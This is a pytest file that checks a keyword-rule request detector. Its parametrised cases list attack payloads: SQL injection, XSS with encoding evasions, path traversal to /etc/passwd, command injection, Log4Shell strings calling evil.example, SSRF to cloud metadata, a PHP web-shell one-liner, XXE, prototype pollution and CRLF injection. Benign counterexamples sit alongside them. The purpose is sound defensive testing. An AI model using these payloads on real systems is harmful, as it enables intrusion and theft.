"""Tests for keyword rules and their light normalisation."""

import pytest

from brain.eyes import normalise
from brain.rules import match_request, match_rules
from scripts.eval_corpus import BENIGN_ODD


@pytest.mark.parametrize(
    ("payload", "rule_id"),
    [
        ("q=1' UNION SELECT email,password FROM users--", "sqli-union-select"),
        ("q=1'/**/UNION/**/SELECT/**/1", "sqli-union-select"),
        ("q=' OR '1'='1", "sqli-tautology"),
        ("id=1' --", "sqli-comment-tail"),
        ("q=1;SELECT SLEEP(5)", "sqli-time-based"),
        ("q=<script>alert(1)</script>", "xss-script-tag"),
        ("q=%3CScRiPt%3Ealert(1)", "xss-script-tag"),
        ("q=%253Cscript%253E", "xss-script-tag"),
        ("q=<img src=x onerror=alert(1)>", "xss-event-handler"),
        ("q=javascript:alert(1)", "xss-javascript-uri"),
        ("file=../../etc/passwd", "path-traversal"),
        ("file=%2e%2e%2fetc%2fpasswd", "path-traversal"),
        ("host=1;cat /etc/passwd", "cmd-injection"),
        # evasions that only the full Eyes normaliser undoes
        ("q=&lt;script&gt;alert(1)", "xss-script-tag"),
        ("q=\uff1cscript\uff1ealert(1)", "xss-script-tag"),
        ("q=java\u200bscript:alert(1)", "xss-javascript-uri"),
        ("q=<scr%00ipt>alert(1)", "xss-script-tag"),
        ("q=1 /*!50000union*/ select 1", "sqli-union-select"),
        ("q=1 union%0aselect 1", "sqli-union-select"),
        ("file=%252e%252e%252fetc%252fpasswd", "path-traversal"),
        ("file=/etc/passwd", "path-traversal-absolute"),
        ("file=file:///etc/shadow", "path-traversal-absolute"),
        ("/rest/products//proc/self/environ/reviews", "path-traversal-absolute"),
        ("file=/PROC/SeLf/ENVirOn", "path-traversal-absolute"),
        ("page=php://filter/convert.base64-encode/resource=index.php", "path-traversal-absolute"),
        ("path=C:\\windows\\system32\\drivers\\etc\\hosts", "path-traversal-absolute"),
        ("f=%2Fvar%2Flog%2Fauth.log", "path-traversal-absolute"),
        # more families
        ("q={{7*7}}", "ssti"),
        ("q={{config.__class__.__init__.__globals__}}", "ssti"),
        ("q=${7*7}", "ssti"),
        ("q=<%= 7*7 %>", "ssti"),
        ("q=${jndi:ldap://evil.example/a}", "log4shell"),
        ("q=${${lower:j}ndi:ldap://evil.example/a}", "log4shell"),
        ('email={"$ne": null}', "nosql-operator"),
        ("user[$ne]=x&pass[$gt]=", "nosql-operator"),
        ("q=*)(uid=*))(|(uid=*", "ldap-injection"),
        ("q=admin)(&)", "ldap-injection"),
        ('q=O:8:"stdClass":0:{}', "deserialization"),
        ("q=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==", "deserialization"),
        ("q=__import__('os').popen('id').read()", "code-injection"),
        ("q=eval(base64_decode('cGhwaW5mbygpOw=='))", "code-injection"),
        ("q=<?php system($_GET['c']); ?>", "code-injection"),
        ("url=http://169.254.169.254/latest/meta-data/", "ssrf"),
        ("url=http://localhost:8080/admin", "ssrf"),
        ("url=dict://localhost:11211/info", "ssrf"),
        ('body=<!DOCTYPE foo [<!ENTITY xxe SYSTEM "x">]><foo>&xxe;</foo>', "xxe"),
        ("a[__proto__][b]=c", "prototype-pollution"),
        ("__proto__.polluted=yes", "prototype-pollution"),
        ("q=%5F%5FPROTO%5F%5F[x]=1", "prototype-pollution"),
        ("q=__pro__proto__to__[x]=1", "prototype-pollution"),
        ("q=\uff3f\uff3fproto\uff3f\uff3f.x=1", "prototype-pollution"),
        ("a.constructor.prototype.x=1", "prototype-pollution"),
        ("constructor[prototype][role]=admin", "prototype-pollution"),
        ("a['constructor']['prototype'].x=1", "prototype-pollution"),
        ('{"constructor": {"prototype": {"admin": true}}}', "prototype-pollution"),
    ],
)
def test_attacks_are_matched(payload, rule_id):
    rule = match_rules(payload)
    assert rule is not None and rule.id == rule_id


@pytest.mark.parametrize(
    "benign",
    [
        "/rest/products/search",
        "q=apple juice",
        "q=select your size",
        "q=rock & roll",
        "email=a@b.com&password=hunter2",
        "/assets/i18n/en.json",
        "q=O'Brien",
        "/assets/public/images/products/etcetera.jpg",
        "q=process self help",
        "q=windows 11 manual",
        "q=profile and file transfer",
        "redirect=https://example.com/home",
        "q=log in",
        "q=the system (and its parts) works well",
        "q=use {{name}} as a placeholder",
        "q=cost is $5 and $10",
        "q=Location: Berlin",
        "q=evaluate the options",
        "q=ldap is a protocol",
        "q=127 apples and 10 pears",
        "q=eval is short for evaluation",
        "q=a (b) (c)",
    ],
)
def test_normal_traffic_is_not_matched(benign):
    assert match_rules(benign) is None


def test_rules_use_the_eyes_normaliser():
    assert normalise("A%2f**%2fB%2520C") == "a b c"


def test_no_harmless_odd_input_trips_a_rule():
    for text in BENIGN_ODD:
        # A line break in a URL query is header injection by design, so multi-line text is body-only.
        query = "" if "\n" in text else f"q={text}"
        assert match_request("/rest/products/search", query, [text]) is None, text


@pytest.mark.parametrize("query", ["q=x%0d%0aSet-Cookie:%20a=b", "q=x\r\nX-Injected: 1", "q=a%0aLocation:%20/evil", "q=%250d%250a"])
def test_line_breaks_in_the_query_or_path_are_header_injection(query):
    assert match_request("/p", query, []).id == "crlf-injection"
    assert match_request("/p%0d%0aX:1", "", []).id == "crlf-injection"


def test_line_breaks_in_a_body_are_just_text():
    assert match_request("/api/Feedbacks", "", ["first line\nsecond line\r\nthird"]) is None
